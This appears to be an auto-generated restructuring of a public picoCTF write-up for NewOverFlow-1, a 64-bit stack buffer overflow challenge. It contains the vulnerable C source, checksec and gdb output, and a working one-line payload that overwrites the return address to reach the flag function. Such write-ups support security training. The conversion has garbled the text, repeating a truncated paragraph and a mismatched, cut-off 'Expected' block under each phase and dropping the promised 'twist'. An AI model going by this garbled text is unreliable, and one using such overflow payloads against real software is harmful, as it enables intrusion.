# NewOverFlow-1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A4214769D357A375`
> Repository: Dvd848/CTFs
> Original path: 2019_picoCTF/NewOverFlow-1.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/NewOverFlow-1.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** picoCTF
**Difficulty:** 

## Description

Lets try moving to 64-bit, but don't worry we'll start easy. Overflow the buffer and change the return address to the flag function in this program.

## Concept

Lets try moving to 64-bit, but don't worry we'll start easy. Overflow the buffer and change the return address to the flag function in this program.

## Objective

Reproduce the documented solution for NewOverFlow-1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

python, pwntools, gdb, checksec, objdump, file, git

## Phases

### analysis: Description:

Lets try moving to 64-bit, but don't worry we'll start easy. Overflow the buffer and change the return address to the flag function in this program.

```c
#include 
#include 
#include 
#include 
#include 

#define BUFFSIZE 64
#define FLAGSIZE 64

void flag() {
  char buf[FLAGSIZE];
  FILE *f = fopen("flag.txt","r");
  if (f == NULL) {
    printf("'flag.txt' missing in the current directory!\n");
    exit(0);
  }

  fgets(buf,FLAGSIZE,f);
  printf(buf);
}

void vuln(){
  char buf[BUFFSIZE];
  gets(buf);
}

int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  gid_t gid = getegid();
  setresgid(gid, gid, gid);
  puts("Welcome to 64-bit. Give me a string that gets you the flag: ");
  vuln();
  return 0;
}
```

**Expected:** return address to the flag function in this program.

### exploitation: Solution:

This should be a pretty simple overflow challenge. However, there's a twist. First, we'll go over the steps that should have worked in a perfect world. From the C file we can see that the program allocates a buffer of 64 bytes, and performs an unbound read into the buffer. Since there's no canary and no PIE enabled, we just have to overrun the return address of vuln with the address of flag and we should see the flag being printed. We start by configuring the system to create a core dump for the

```bash
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# ulimit -c unlimited
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# echo ~/core/core_dump > /proc/sys/kernel/core_pattern
```

**Expected:** root@kali:/media/sf_CTFs/pico/NewOverFlow-1# checksec.sh -f ./vuln
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified                                                                                     Fortifiable  FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   72 Symbols      No      0                                                                                             6./vuln
...
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# cyclic -n 8 100 | ./vuln
Welcome to 64-bit. Give me a string that gets you the flag:
Segmentation fault (core dumped)
...
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# gdb ./vuln ~/core/core_dump 2>/dev/null
GNU gdb (Debian 7.12-6+b1) 7.12.0.20161007-git
Copyright (C) 2016 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later 
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.  Type "show copying"
and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuratio

### exploitation: Solution: (command 2)

This should be a pretty simple overflow challenge. However, there's a twist. First, we'll go over the steps that should have worked in a perfect world. From the C file we can see that the program allocates a buffer of 64 bytes, and performs an unbound read into the buffer. Since there's no canary and no PIE enabled, we just have to overrun the return address of vuln with the address of flag and we should see the flag being printed. We start by configuring the system to create a core dump for the

```bash
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# objdump -D ./vuln | grep ""
0000000000400767 :
```

**Expected:** root@kali:/media/sf_CTFs/pico/NewOverFlow-1# checksec.sh -f ./vuln
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified                                                                                     Fortifiable  FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   72 Symbols      No      0                                                                                             6./vuln
...
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# cyclic -n 8 100 | ./vuln
Welcome to 64-bit. Give me a string that gets you the flag:
Segmentation fault (core dumped)
...
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# gdb ./vuln ~/core/core_dump 2>/dev/null
GNU gdb (Debian 7.12-6+b1) 7.12.0.20161007-git
Copyright (C) 2016 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later 
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.  Type "show copying"
and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuratio

### exploitation: Solution: (command 3)

This should be a pretty simple overflow challenge. However, there's a twist. First, we'll go over the steps that should have worked in a perfect world. From the C file we can see that the program allocates a buffer of 64 bytes, and performs an unbound read into the buffer. Since there's no canary and no PIE enabled, we just have to overrun the return address of vuln with the address of flag and we should see the flag being printed. We start by configuring the system to create a core dump for the

```bash
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# python -c "print 'A'*72 + '\x67\x07\x40\x00\x00\x00\x00\x00'" | ./vuln
Welcome to 64-bit. Give me a string that gets you the flag:
<REDACTED_FLAG>
Segmentation fault (core dumped)
```

**Expected:** root@kali:/media/sf_CTFs/pico/NewOverFlow-1# checksec.sh -f ./vuln
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified                                                                                     Fortifiable  FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   72 Symbols      No      0                                                                                             6./vuln
...
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# cyclic -n 8 100 | ./vuln
Welcome to 64-bit. Give me a string that gets you the flag:
Segmentation fault (core dumped)
...
root@kali:/media/sf_CTFs/pico/NewOverFlow-1# gdb ./vuln ~/core/core_dump 2>/dev/null
GNU gdb (Debian 7.12-6+b1) 7.12.0.20161007-git
Copyright (C) 2016 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later 
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.  Type "show copying"
and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuratio

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_picoCTF/NewOverFlow-1.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/NewOverFlow-1.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
